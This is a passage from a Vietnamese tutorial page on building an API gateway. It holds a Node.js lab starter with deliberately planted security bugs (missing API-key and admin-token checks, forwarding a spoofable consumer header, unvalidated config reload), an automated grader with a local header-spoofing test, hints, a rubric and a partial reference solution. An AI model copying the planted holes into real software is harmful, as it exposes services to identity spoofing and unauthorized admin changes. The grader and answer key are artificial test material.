  res.end(JSON.stringify({ service: 'equipment-node', error: 'Not found', path: req.url }));
});

const lockersService = http.createServer((req, res) =&gt; {
  <span class="tok-comment">// BUG (TODO 3): nhan thang luu luong goi vong khong kiem tra INTERNAL_SECRET</span>
  if (req.url === '/available') {
    res.writeHead(200, { 'content-type': 'application/json' });
    res.end(
      JSON.stringify({
        service: 'lockers-spring',
        path: req.url,
        consumer: req.headers['x-consumer-id'] ?? 'anonymous',
        lockers: ['B1-04', 'B1-09'],
      })
    );
    return;
  }
  res.writeHead(404, { 'content-type': 'application/json' });
  res.end(JSON.stringify({ service: 'lockers-spring', error: 'Not found', path: req.url }));
});

<span class="tok-comment">// ---- 2. Trang thai khai bao (che do DB-less) ----</span>
let liveConfig = {
  mode: 'db-less',
  services: {
    'equipment-svc': &#96;http://127.0.0.1:&#36;{PORT_EQUIPMENT}&#96;,
    'lockers-svc': &#96;http://127.0.0.1:&#36;{PORT_LOCKERS}&#96;,
  },
  routes: [
    <span class="tok-comment">// BUG (TODO 1): vo tinh de stripPath: false -&gt; backend nhan /api/equipment/items (404)</span>
    { name: 'equipment-route', prefix: '/api/equipment', service: 'equipment-svc', stripPath: false },
    { name: 'lockers-route', prefix: '/api/lockers', service: 'lockers-svc', stripPath: true },
  ],
  consumers: {
    'key-free-01': { id: 'student-free', limitPerMin: 2 },
    'key-pro-01': { id: 'club-pro', limitPerMin: 5 },
  },
};

<span class="tok-comment">// ---- 3. Gateway Proxy khoi dau con loi (cong 21430) ----</span>
const proxyServer = http.createServer(async (req, res) =&gt; {
  if (req.url === '/healthz') {
    res.writeHead(200, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ status: 'ok', mode: liveConfig.mode }));
    return;
  }

  const route = liveConfig.routes.find((r) =&gt; req.url.startsWith(r.prefix));
  if (!route) {
    res.writeHead(404, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ message: 'no Route matched with those values' }));
    return;
  }

  <span class="tok-comment">// BUG (TODO 2): bo qua kiem API key va gioi han luot goi theo consumer</span>
  const upstreamPath = route.stripPath ? req.url.slice(route.prefix.length) || '/' : req.url;
  const baseUrl = liveConfig.services[route.service];

  if (!baseUrl) {
    res.writeHead(502, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ error: 'Bad Gateway: unknown upstream service' }));
    return;
  }

  <span class="tok-comment">// BUG (TODO 3): chuyen nguyen header x-consumer-id cua client (lo hong gia mao!)</span>
  <span class="tok-comment">// BUG (TODO 5): thieu header X-Request-Id va thieu log truy cap</span>
  const headers = {};
  if (req.headers['x-consumer-id']) {
    headers['x-consumer-id'] = String(req.headers['x-consumer-id']);
  }

  try {
    const upstream = await fetch(&#96;&#36;{baseUrl}&#36;{upstreamPath}&#96;, { headers });
    const body = await upstream.text();
    res.writeHead(upstream.status, { 'content-type': 'application/json' });
    res.end(body);
  } catch {
    res.writeHead(502, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ error: 'Bad Gateway: upstream unreachable' }));
  }
});

<span class="tok-comment">// ---- 4. Admin API khoi dau con loi (cong 21431) ----</span>
const adminServer = http.createServer(async (req, res) =&gt; {
  <span class="tok-comment">// BUG (TODO 4a): khong kiem tra admin token</span>
  if (req.method === 'GET' &amp;&amp; req.url === '/status') {
    res.writeHead(200, { 'content-type': 'application/json' });
    res.end(
      JSON.stringify({
        mode: liveConfig.mode,
        services: Object.keys(liveConfig.services).length,
        routes: liveConfig.routes.length,
      })
    );
    return;
  }

  <span class="tok-comment">// BUG (TODO 4b): cho phep ghi le POST /routes trong che do DB-less</span>
  if (req.method === 'POST' &amp;&amp; req.url === '/routes') {
    const body = JSON.parse((await readBody(req)) || '{}');
    liveConfig.routes.push(body);
    res.writeHead(201, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ created: body.name ?? 'unnamed' }));
    return;
  }

  <span class="tok-comment">// BUG (TODO 4c): ghi de liveConfig TRUOC khi kiem tra — cau hinh loi xoa sach route song!</span>
  if (req.method === 'POST' &amp;&amp; req.url === '/config') {
    const nextCfg = JSON.parse((await readBody(req)) || '{}');
    liveConfig = { ...liveConfig, ...nextCfg };
    res.writeHead(201, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ reloaded: true }));
    return;
  }

  res.writeHead(404, { 'content-type': 'application/json' });
  res.end(JSON.stringify({ error: 'Admin endpoint not found' }));
});

<span class="tok-comment">// ---- 5. Bo cham tu dong 10 diem cho Lab Chuong 0 ----</span>
async function runGrader() {
  const results = [];
  const check = (id, pts, title, passed, detail) =&gt; {
    results.push({ id, pts, title, passed, detail });
    console.log(&#96;[&#36;{passed ? 'PASS' : 'FAIL'}] (&#36;{passed ? pts : 0}/&#36;{pts}) &#36;{id} &#36;{title} -&gt; &#36;{detail}&#96;);
  };

  const rHealth = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/healthz&#96;);
  check('C1', 1, 'Proxy /healthz smoke-test', rHealth.status === 200, &#96;HTTP &#36;{rHealth.status}&#96;);

  const rEquip = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/equipment/items&#96;, {
    headers: { 'x-api-key': 'key-free-01' },
  });
  const equipJson = await rEquip.json();
  check(
    'C2', 1, 'Route /api/equipment/items strips prefix to /items',
    rEquip.status === 200 &amp;&amp; equipJson.service === 'equipment-node' &amp;&amp; equipJson.path === '/items',
    &#96;HTTP &#36;{rEquip.status}, path=&#36;{equipJson.path}&#96;
  );

  const rNoKey = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/lockers/available&#96;);
  check('C3', 1, 'Missing API key blocked at door (401)', rNoKey.status === 401, &#96;HTTP &#36;{rNoKey.status}&#96;);

  await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/lockers/available&#96;, { headers: { 'x-api-key': 'key-free-01' } });
  const rLimit = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/lockers/available&#96;, {
    headers: { 'x-api-key': 'key-free-01' },
  });
  check(
    'C4', 1, 'Free consumer exceeds limit=2 -&gt; 429 + Retry-After',
    rLimit.status === 429 &amp;&amp; Boolean(rLimit.headers.get('retry-after')),
    &#96;HTTP &#36;{rLimit.status}, Retry-After=&#36;{rLimit.headers.get('retry-after') ?? 'none'}&#96;
  );

  const rSpoof = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/lockers/available&#96;, {
    headers: { 'x-api-key': 'key-pro-01', 'x-consumer-id': 'admin-spoofed' },
  });
  const spoofJson = await rSpoof.json();
  check(
    'C5', 1, 'Spoofed x-consumer-id overwritten to real consumer',
    rSpoof.status === 200 &amp;&amp; spoofJson.consumer === 'club-pro',
    &#96;HTTP &#36;{rSpoof.status}, consumer=&#36;{spoofJson.consumer ?? 'none'}&#96;
  );

  const rBypass = await fetch(&#96;http://127.0.0.1:&#36;{PORT_LOCKERS}/available&#96;);
  check('C6', 1, 'Direct bypass to lockers-spring blocked (403)', rBypass.status === 403, &#96;HTTP &#36;{rBypass.status}&#96;);

  const reqId = rSpoof.headers.get('x-request-id');
  check('C7', 1, 'Gateway returns X-Request-Id header', Boolean(reqId), &#96;X-Request-Id=&#36;{reqId ?? 'missing'}&#96;);

  const rAdminNoAuth = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ADMIN}/status&#96;);
  check('C8', 1, 'Admin API rejects call without admin token (403)', rAdminNoAuth.status === 403, &#96;HTTP &#36;{rAdminNoAuth.status}&#96;);

  const rInc = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ADMIN}/routes&#96;, {
    method: 'POST',
    headers: { 'content-type': 'application/json', 'x-admin-token': ADMIN_TOKEN },
    body: JSON.stringify({ name: 'rogue', prefix: '/rogue', service: 'lockers-svc' }),
  });
  check('C9', 1, 'DB-less Admin API blocks incremental POST /routes (405)', rInc.status === 405, &#96;HTTP &#36;{rInc.status}&#96;);

  const rBadCfg = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ADMIN}/config&#96;, {
    method: 'POST',
    headers: { 'content-type': 'application/json', 'x-admin-token': ADMIN_TOKEN },
    body: JSON.stringify({
      services: { 'equipment-svc': &#96;http://127.0.0.1:&#36;{PORT_EQUIPMENT}&#96; },
      routes: [{ name: 'bad-route', prefix: '/api/ghost', service: 'missing-svc', stripPath: true }],
    }),
  });
  const rAfterBad = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/lockers/available&#96;, {
    headers: { 'x-api-key': 'key-pro-01' },
  });
  check(
    'C10', 1, 'Broken POST /config rejected (400) &amp; live routes survive (200)',
    rBadCfg.status === 400 &amp;&amp; rAfterBad.status === 200,
    &#96;reload=HTTP &#36;{rBadCfg.status}, liveRouteAfter=HTTP &#36;{rAfterBad.status}&#96;
  );

  const earned = results.reduce((sum, r) =&gt; sum + (r.passed ? r.pts : 0), 0);
  console.log(&#96;&#92;n=== LAB 0 STARTER SCORE: &#36;{earned}/10 (pass threshold: 7/10) ===&#96;);
  process.exitCode = earned === 10 ? 0 : 1;
}

const safetyTimer = setTimeout(() =&gt; {
  console.error('Safety timeout hit — exiting.');
  process.exit(1);
}, 10000);
safetyTimer.unref();

try {
  await Promise.all([
    listen(equipmentService, PORT_EQUIPMENT),
    listen(lockersService, PORT_LOCKERS),
    listen(proxyServer, PORT_PROXY),
    listen(adminServer, PORT_ADMIN),
  ]);
  await runGrader();
} finally {
  clearTimeout(safetyTimer);
  await Promise.all([
    close(proxyServer),
    close(adminServer),
    close(equipmentService),
    close(lockersService),
  ]);
}</code></pre>

<p>Output thật khi chạy <code>node chay/api-gateway-0-3-lab/01-starter-gateway.mjs</code> lúc chưa sửa (thoát mã <code>1</code> vì <code>earned &lt; 10</code>):</p>
<div class="out">[PASS] (1/1) C1 Proxy /healthz smoke-test -&gt; HTTP 200
[FAIL] (0/1) C2 Route /api/equipment/items strips prefix to /items -&gt; HTTP 404, path=/api/equipment/items
[FAIL] (0/1) C3 Missing API key blocked at door (401) -&gt; HTTP 200
[FAIL] (0/1) C4 Free consumer exceeds limit=2 -&gt; 429 + Retry-After -&gt; HTTP 200, Retry-After=none
[FAIL] (0/1) C5 Spoofed x-consumer-id overwritten to real consumer -&gt; HTTP 200, consumer=admin-spoofed
[FAIL] (0/1) C6 Direct bypass to lockers-spring blocked (403) -&gt; HTTP 200
[FAIL] (0/1) C7 Gateway returns X-Request-Id header -&gt; X-Request-Id=missing
[FAIL] (0/1) C8 Admin API rejects call without admin token (403) -&gt; HTTP 200
[FAIL] (0/1) C9 DB-less Admin API blocks incremental POST /routes (405) -&gt; HTTP 201
[FAIL] (0/1) C10 Broken POST /config rejected (400) &amp; live routes survive (200) -&gt; reload=HTTP 201, liveRouteAfter=HTTP 404

=== LAB 0 STARTER SCORE: 1/10 (pass threshold: 7/10) ===</div>

<p>Nhìn kỹ dòng <code>C5</code> và <code>C10</code> trong output thật ở trên: ở <code>C5</code>, kẻ tấn công tự gửi <code>x-consumer-id: admin-spoofed</code> và <code>lockers-spring</code> tin thật luôn! Còn ở <code>C10</code>, đẩy một tệp cấu hình hỏng lên <code>POST /config</code> lại nhận <code>HTTP 201</code> rồi quét sạch luôn tuyến <code>/api/lockers/available</code> đang chạy ngon lành thành <code>HTTP 404</code>.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — quên khoá <code>127.0.0.1:8001:8001</code> hoặc gõ <code>localhost</code> bên trong tệp <code>kong.yml</code> chạy Docker.</strong> Đây là hai lỗi kinh điển làm sinh viên và cả dev mới đi làm mất hàng giờ ngay ngày đầu cài Kong. Thứ nhất, viết <code>ports: ["8001:8001"]</code> mở thẳng Admin API ra <code>0.0.0.0</code> cho cả mạng ngoài (trên máy chủ Linux, luật iptables của Docker còn vượt qua cả UFW!); hãy luôn khoá <code>127.0.0.1:8001:8001</code> phía máy thật và chỉ đặt <code>KONG_ADMIN_LISTEN=0.0.0.0:8001</code> bên trong container. Thứ hai, viết <code>url: http://localhost:21432</code> trong <code>kong.yml</code> sẽ làm Kong tự gọi vào chính container của nó rồi trả <code>502 Bad Gateway</code> — phải dùng tên service trong Compose hoặc <code>http://host.docker.internal:&lt;cổng&gt;</code>.</p></div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — tin header từ client hoặc ghi đè cấu hình đang chạy trước khi kiểm hợp lệ.</strong> Không bao giờ chuyển tiếp nguyên văn <code>x-consumer-id</code> từ bên ngoài xuống service nội bộ, và không bao giờ thay <code>liveConfig</code> trước khi kiểm xem mọi route có trỏ đúng service tồn tại hay không. Chỉ một lỗi gõ nhầm đẩy lên trước khi kiểm có thể làm toàn bộ endpoint đang khoẻ rơi xuống <code>404</code> hoặc <code>502</code> trong chớp mắt — đúng nhóm sự cố "cấu hình sai lan toàn hệ" bạn đã thấy ở Chương 0.</p></div>

<h3>💡 Gợi ý theo 3 bậc (tự làm trước khi đọc)</h3>
<p>Bạn hãy tự sửa trên bản sao của <code>01-starter-gateway.mjs</code> trước. Kẹt thì mở dần từ Bậc 1 sang Bậc 2 rồi mới tới Bậc 3.</p>

<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Bậc 1 — Hướng nghĩ (mỗi lỗi nằm ở trạm nào)</div><div class="lz-nsub"><strong>C2:</strong> kiểm lại cờ <code>stripPath</code> trong <code>liveConfig.routes</code>. <strong>C3–C4:</strong> đặt bước tra API key và bộ đếm <code>Map</code> theo consumer ngay sau khi khớp route, trước lúc gọi <code>fetch()</code>. <strong>C5–C6:</strong> tạo đối tượng header mới chỉ từ <code>consumer.id</code> đã xác thực + <code>INTERNAL_SECRET</code>, đồng thời kiểm khoá bí mật đó ở đầu hai server backend. <strong>C7–C10:</strong> viết hàm <code>send()</code> gắn <code>x-request-id</code> + log truy cập, khoá <code>adminServer</code> bằng <code>ADMIN_TOKEN</code>, trả <code>405</code> cho <code>POST /routes</code>, và kiểm <code>candidate</code> trước khi gán lại <code>liveConfig</code>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Bậc 2 — Khoanh vùng điểm dễ sót</div><div class="lz-nsub">Vì sao <code>C4</code> chỉ gọi thêm hai lần mà đã đòi <code>429</code>? Vì ở <code>C2</code>, tài khoản <code>student-free</code> (hạn mức 2/phút) ĐÃ dùng mất 1 lượt trên <code>/api/equipment/items</code> rồi! Hãy đếm theo khoá <code>consumer.id</code> (chung cho mọi route), không đếm rời từng URL, và nhớ gắn header <code>retry-after</code> theo đơn vị giây. Ở <code>C10</code>, kiểm từng phần tử <code>r</code> trong <code>candidate.routes</code> xem <code>cfg.services[r.service]</code> có tồn tại hay không.</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Bậc 3 — Bảng kiểm gần lời giải</div><div class="lz-nsub">1) Đổi <code>stripPath: true</code> cho <code>equipment-route</code>. 2) Nếu <code>!consumer</code> trả ngay <code>401</code>. 3) Tăng <code>bucket.count</code>; nếu <code>bucket.count &gt; consumer.limitPerMin</code> trả <code>429</code> kèm <code>ratelimit-limit</code>, <code>ratelimit-remaining</code>, <code>ratelimit-reset</code>, <code>retry-after</code>. 4) Chỉ chuyển đúng 3 header tin cậy: <code>x-consumer-id: consumer.id</code>, <code>x-request-id: reqId</code>, <code>x-internal-gateway-secret: INTERNAL_SECRET</code>. 5) Chỉ gán lại <code>liveConfig</code> khi <code>validateDeclarativeConfig(candidate) === null</code>.</div></div></div>
</div>

<h3>📏 Bảng chấm điểm (Rubric — tổng 10 điểm, đạt từ 7/10)</h3>
<table>
  <thead>
    <tr><th>Phép kiểm</th><th>Kiến thức Chương 0 được kiểm tra</th><th>Hành vi đạt chuẩn</th><th>Điểm</th></tr>
  </thead>
  <tbody>
    <tr><td><code>C1</code></td><td>Smoke-test đường dẫn sức khoẻ (Bài 0.9 / 0.2)</td><td><code>GET /healthz</code> trả <code>200 OK</code></td><td>1</td></tr>
    <tr><td><code>C2</code></td><td>Khớp tiền tố route &amp; <code>strip_path</code> (Bài 0.8 / 0.2)</td><td><code>/api/equipment/items</code> vào <code>equipment-node</code> thành <code>/items</code> (<code>200</code>)</td><td>1</td></tr>
    <tr><td><code>C3</code></td><td>Kiểm vé ngay tại cửa vào (Bài 0.8)</td><td>Thiếu <code>x-api-key</code> bị chặn <code>401</code>, không chạm service</td><td>1</td></tr>
    <tr><td><code>C4</code></td><td>Rate limit theo consumer &amp; RFC 6585 (Bài 0.8 / 0.1)</td><td>Lượt thứ 3 của <code>student-free</code> (hạn 2) trả <code>429</code> + <code>Retry-After</code></td><td>1</td></tr>
    <tr><td><code>C5</code></td><td>Chống giả mạo danh tính (Bài 0.8)</td><td>Header <code>x-consumer-id: admin-spoofed</code> bị ghi đè thành <code>club-pro</code></td><td>1</td></tr>
    <tr><td><code>C6</code></td><td>Khoá cửa sau chống đi vòng (Bài 0.8 / 0.1)</td><td>Gọi thẳng cổng <code>lockers-spring</code> trả <code>403</code></td><td>1</td></tr>
    <tr><td><code>C7</code></td><td>Mã lần vết &amp; log truy cập (Bài 0.8 / 0.9)</td><td>Phản hồi có <code>X-Request-Id</code> và in log kèm route + thời gian</td><td>1</td></tr>
    <tr><td><code>C8</code></td><td>Bảo vệ Admin API (Bài 0.2)</td><td>Gọi Admin API thiếu token bị chặn <code>403</code></td><td>1</td></tr>
    <tr><td><code>C9</code></td><td>Tính bất biến chế độ DB-less (Bài 0.2)</td><td>Ghi lẻ <code>POST /routes</code> trả <code>405 Method Not Allowed</code></td><td>1</td></tr>
    <tr><td><code>C10</code></td><td>Nạp cấu hình khai báo nguyên tử (Bài 0.2)</td><td><code>POST /config</code> hỏng trả <code>400</code> và route đang chạy vẫn trả <code>200</code></td><td>1</td></tr>
  </tbody>
</table>

<h3>✅ Lời giải tham khảo (làm xong mới đọc)</h3>
<p>So sánh bản sửa của bạn với tệp <code>chay/api-gateway-0-3-lab/02-reference-solution.mjs</code> (dùng dải cổng <code>21440–21443</code> để không đụng bản khởi đầu):</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-3-lab/02-reference-solution.mjs</span>
<span class="tok-comment">// Loi giai tham khao Lab 0: "Cong muon tu &amp; thiet bi" — dat tron 10/10 diem.</span>
<span class="tok-comment">// Chay bang Node 22+: node chay/api-gateway-0-3-lab/02-reference-solution.mjs</span>
import http from 'node:http';

const PORT_PROXY = 21440;
const PORT_ADMIN = 21441;
const PORT_EQUIPMENT = 21442;
const PORT_LOCKERS = 21443;

const INTERNAL_SECRET = 'hub-internal-secret-ch0';
const ADMIN_TOKEN = 'admin-local-token-ch0';

const listen = (server, port) =&gt;
  new Promise((resolve, reject) =&gt; {
    server.once('error', reject);
    server.listen(port, '127.0.0.1', () =&gt; resolve());
  });

const close = (server) =&gt;
  new Promise((resolve) =&gt; server.close(() =&gt; resolve()));

const readBody = (req) =&gt;
  new Promise((resolve) =&gt; {
    const chunks = [];
    req.on('data', (c) =&gt; chunks.push(c));
    req.on('end', () =&gt; resolve(Buffer.concat(chunks).toString('utf8')));
  });

<span class="tok-comment">// ---- 1. Hai service da khoa cua sau (chan goi vong thieu INTERNAL_SECRET) ----</span>
function createProtectedService(serviceName, expectedPath, payloadKey, items) {
  return http.createServer((req, res) =&gt; {
    if (req.headers['x-internal-gateway-secret'] !== INTERNAL_SECRET) {
      res.writeHead(403, { 'content-type': 'application/json' });
      res.end(JSON.stringify({ service: serviceName, error: 'Forbidden: direct bypass blocked' }));
      return;
    }
    if (req.url === expectedPath) {
      res.writeHead(200, { 'content-type': 'application/json' });
      res.end(
        JSON.stringify({
          service: serviceName,
          path: req.url,
          consumer: req.headers['x-consumer-id'] ?? 'anonymous',
          requestId: req.headers['x-request-id'] ?? 'none',
          [payloadKey]: items,
        })
      );
      return;
    }
    res.writeHead(404, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ service: serviceName, error: 'Not found', path: req.url }));
  });
}

const equipmentService = createProtectedService(
  'equipment-node', '/items', 'items', ['Oscilloscope-01', 'RaspberryPi-5']
);
const lockersService = createProtectedService(
  'lockers-spring', '/available', 'lockers', ['B1-04', 'B1-09']
);

<span class="tok-comment">// ---- 2. Trang thai DB-less + ham kiem tra tinh hop le ----</span>
let liveConfig = {
  mode: 'db-less',
  services: {
    'equipment-svc': &#96;http://127.0.0.1:&#36;{PORT_EQUIPMENT}&#96;,
    'lockers-svc': &#96;http://127.0.0.1:&#36;{PORT_LOCKERS}&#96;,
  },
  routes: [
    { name: 'equipment-route', prefix: '/api/equipment', service: 'equipment-svc', stripPath: true },
    { name: 'lockers-route', prefix: '/api/lockers', service: 'lockers-svc', stripPath: true },
  ],
  consumers: {
    'key-free-01': { id: 'student-free', limitPerMin: 2 },
    'key-pro-01': { id: 'club-pro', limitPerMin: 5 },
  },
};

function validateDeclarativeConfig(cfg) {
  if (!cfg || typeof cfg !== 'object') return 'config must be a JSON object';
  if (!cfg.services || typeof cfg.services !== 'object' || Object.keys(cfg.services).length === 0) {
    return 'config must define at least one service';
  }
  if (!Array.isArray(cfg.routes) || cfg.routes.length === 0) {
    return 'config must define at least one route';
  }
  for (const r of cfg.routes) {
    if (!r.name || !r.prefix || !r.service) {
      return &#96;route missing required fields (name/prefix/service)&#96;;
    }
    if (!cfg.services[r.service]) {
      return &#96;route "&#36;{r.name}" references unknown service "&#36;{r.service}"&#96;;
    }
  }
  return null;
}

<span class="tok-comment">// Bo dem 60 giay tu request dau cua moi consumer (luu trong RAM nhu Kong policy: local,</span>
<span class="tok-comment">// nhung luu y Kong dem theo tung phut dong ho)</span>
const counters = new Map();
let seq = 0;

<span class="tok-comment">// ---- 3. Gateway Proxy da va du 5 loi (cong 21440) ----</span>
const proxyServer = http.createServer(async (req, res) =&gt; {
  const startMs = performance.now();
  const reqId = &#96;gw-&#36;{String(++seq).padStart(3, '0')}&#96;;

  const send = (status, bodyObj, extraHeaders = {}, logTarget = 'gateway') =&gt; {
    const ms = (performance.now() - startMs).toFixed(1);
    res.writeHead(status, {
      'content-type': 'application/json',
      'x-request-id': reqId,
      ...extraHeaders,
    });
    res.end(typeof bodyObj === 'string' ? bodyObj : JSON.stringify(bodyObj));
    console.log(&#96;[GW-ACCESS] &#36;{reqId} &#36;{req.method} &#36;{req.url} -&gt; &#36;{logTarget} &#36;{status} (&#36;{ms}ms)&#96;);
  };

  if (req.url === '/healthz') {
    send(200, { status: 'ok', mode: liveConfig.mode }, {}, 'healthz');
    return;
  }

  const route = [...liveConfig.routes]
    .sort((a, b) =&gt; b.prefix.length - a.prefix.length)
    .find((r) =&gt; req.url.startsWith(r.prefix));

  if (!route) {
    send(404, { message: 'no Route matched with those values' }, {}, 'no-route');
    return;
  }

  const apiKey = req.headers['x-api-key'];
  const consumer = apiKey ? liveConfig.consumers[String(apiKey)] : null;
  if (!consumer) {
    send(401, { message: 'No API key found in request' }, {}, 'key-auth');
    return;
  }

  const now = Date.now();
  const bucket = counters.get(consumer.id) ?? { count: 0, resetAt: now + 60_000 };
  if (now &gt;= bucket.resetAt) {
    bucket.count = 0;
    bucket.resetAt = now + 60_000;
  }
  bucket.count += 1;
  counters.set(consumer.id, bucket);

  const remaining = Math.max(0, consumer.limitPerMin - bucket.count);
  const resetSec = Math.max(1, Math.ceil((bucket.resetAt - now) / 1000));
  const rlHeaders = {
    'ratelimit-limit': String(consumer.limitPerMin),
    'ratelimit-remaining': String(remaining),
    'ratelimit-reset': String(resetSec),
  };

  if (bucket.count &gt; consumer.limitPerMin) {
    send(
      429,
      { message: 'API rate limit exceeded' },
      { ...rlHeaders, 'retry-after': String(resetSec) },
      &#96;rate-limit:&#36;{consumer.id}&#96;
    );
    return;
  }

  let upstreamPath = req.url;
  if (route.stripPath) {
    upstreamPath = req.url.slice(route.prefix.length) || '/';
  }

  const baseUrl = liveConfig.services[route.service];
  try {
    const upstream = await fetch(&#96;&#36;{baseUrl}&#36;{upstreamPath}&#96;, {
      method: req.method,
      headers: {
        'x-consumer-id': consumer.id,
        'x-request-id': reqId,
        'x-internal-gateway-secret': INTERNAL_SECRET,
      },
    });
    const text = await upstream.text();
    send(upstream.status, text, rlHeaders, &#96;&#36;{route.service}&#36;{upstreamPath}&#96;);
  } catch {
    send(502, { message: 'Bad Gateway: upstream unreachable' }, rlHeaders, &#96;&#36;{route.service}:err&#96;);
  }
});

<span class="tok-comment">// ---- 4. Admin API DB-less da gia co (cong 21441) ----</span>
const adminServer = http.createServer(async (req, res) =&gt; {
  if (req.headers['x-admin-token'] !== ADMIN_TOKEN) {
    res.writeHead(403, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ error: 'Forbidden: Admin API requires valid token' }));
    return;
  }

  if (req.method === 'GET' &amp;&amp; req.url === '/status') {
    res.writeHead(200, { 'content-type': 'application/json' });
    res.end(
      JSON.stringify({
        mode: liveConfig.mode,
        services: Object.keys(liveConfig.services).length,
        routes: liveConfig.routes.length,
      })
    );
    return;
  }

  if (req.method === 'POST' &amp;&amp; req.url === '/routes') {
    res.writeHead(405, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ message: 'cannot create routes in DB-less mode; use POST /config' }));
    return;
  }

  if (req.method === 'POST' &amp;&amp; req.url === '/config') {
    let candidate;
    try {
      candidate = JSON.parse((await readBody(req)) || '{}');
    } catch {
      res.writeHead(400, { 'content-type': 'application/json' });
      res.end(JSON.stringify({ error: 'Invalid JSON payload' }));
      return;
    }
    const err = validateDeclarativeConfig(candidate);
    if (err) {
      res.writeHead(400, { 'content-type': 'application/json' });
      res.end(JSON.stringify({ error: &#96;declarative validation failed: &#36;{err}&#96; }));
      return;
    }
    liveConfig = {
      ...liveConfig,
      services: candidate.services,
      routes: candidate.routes,
      consumers: candidate.consumers ?? liveConfig.consumers,
    };
    res.writeHead(201, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ reloaded: true, services: Object.keys(liveConfig.services).length, routes: liveConfig.routes.length }));
    return;
  }

  res.writeHead(404, { 'content-type': 'application/json' });
  res.end(JSON.stringify({ error: 'Admin endpoint not found' }));
});

<span class="tok-comment">// ---- 5. Cung bo cham tu dong 10 diem cho Lab Chuong 0 ----</span>
async function runGrader() {
  const results = [];
  const check = (id, pts, title, passed, detail) =&gt; {
    results.push({ id, pts, title, passed, detail });
    console.log(&#96;[&#36;{passed ? 'PASS' : 'FAIL'}] (&#36;{passed ? pts : 0}/&#36;{pts}) &#36;{id} &#36;{title} -&gt; &#36;{detail}&#96;);
  };

  const rHealth = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/healthz&#96;);
  check('C1', 1, 'Proxy /healthz smoke-test', rHealth.status === 200, &#96;HTTP &#36;{rHealth.status}&#96;);

  const rEquip = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/equipment/items&#96;, {
    headers: { 'x-api-key': 'key-free-01' },
  });
  const equipJson = await rEquip.json();
  check(
    'C2',
    1,
    'Route /api/equipment/items strips prefix to /items',
    rEquip.status === 200 &amp;&amp; equipJson.service === 'equipment-node' &amp;&amp; equipJson.path === '/items',
    &#96;HTTP &#36;{rEquip.status}, path=&#36;{equipJson.path}&#96;
  );

  const rNoKey = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/lockers/available&#96;);
  check('C3', 1, 'Missing API key blocked at door (401)', rNoKey.status === 401, &#96;HTTP &#36;{rNoKey.status}&#96;);

  await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/lockers/available&#96;, { headers: { 'x-api-key': 'key-free-01' } });
  const rLimit = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/lockers/available&#96;, {
    headers: { 'x-api-key': 'key-free-01' },
  });
  check(
    'C4',
    1,
    'Free consumer exceeds limit=2 -&gt; 429 + Retry-After',
    rLimit.status === 429 &amp;&amp; Boolean(rLimit.headers.get('retry-after')),
    &#96;HTTP &#36;{rLimit.status}, Retry-After=&#36;{rLimit.headers.get('retry-after') ?? 'none'}&#96;
  );

  const rSpoof = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/lockers/available&#96;, {
    headers: { 'x-api-key': 'key-pro-01', 'x-consumer-id': 'admin-spoofed' },
  });
  const spoofJson = await rSpoof.json();
  check(
    'C5',
    1,
    'Spoofed x-consumer-id overwritten to real consumer',
    rSpoof.status === 200 &amp;&amp; spoofJson.consumer === 'club-pro',
    &#96;HTTP &#36;{rSpoof.status}, consumer=&#36;{spoofJson.consumer ?? 'none'}&#96;
  );

  const rBypass = await fetch(&#96;http://127.0.0.1:&#36;{PORT_LOCKERS}/available&#96;);
  check('C6', 1, 'Direct bypass to lockers-spring blocked (403)', rBypass.status === 403, &#96;HTTP &#36;{rBypass.status}&#96;);

  const reqId = rSpoof.headers.get('x-request-id');
  check('C7', 1, 'Gateway returns X-Request-Id header', Boolean(reqId), &#96;X-Request-Id=&#36;{reqId ?? 'missing'}&#96;);

  const rAdminNoAuth = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ADMIN}/status&#96;);
  check('C8', 1, 'Admin API rejects call without admin token (403)', rAdminNoAuth.status === 403, &#96;HTTP &#36;{rAdminNoAuth.status}&#96;);

  const rInc = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ADMIN}/routes&#96;, {
    method: 'POST',
    headers: { 'content-type': 'application/json', 'x-admin-token': ADMIN_TOKEN },
    body: JSON.stringify({ name: 'rogue', prefix: '/rogue', service: 'lockers-svc' }),
  });
  check('C9', 1, 'DB-less Admin API blocks incremental POST /routes (405)', rInc.status === 405, &#96;HTTP &#36;{rInc.status}&#96;);

  const rBadCfg = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ADMIN}/config&#96;, {
    method: 'POST',
    headers: { 'content-type': 'application/json', 'x-admin-token': ADMIN_TOKEN },
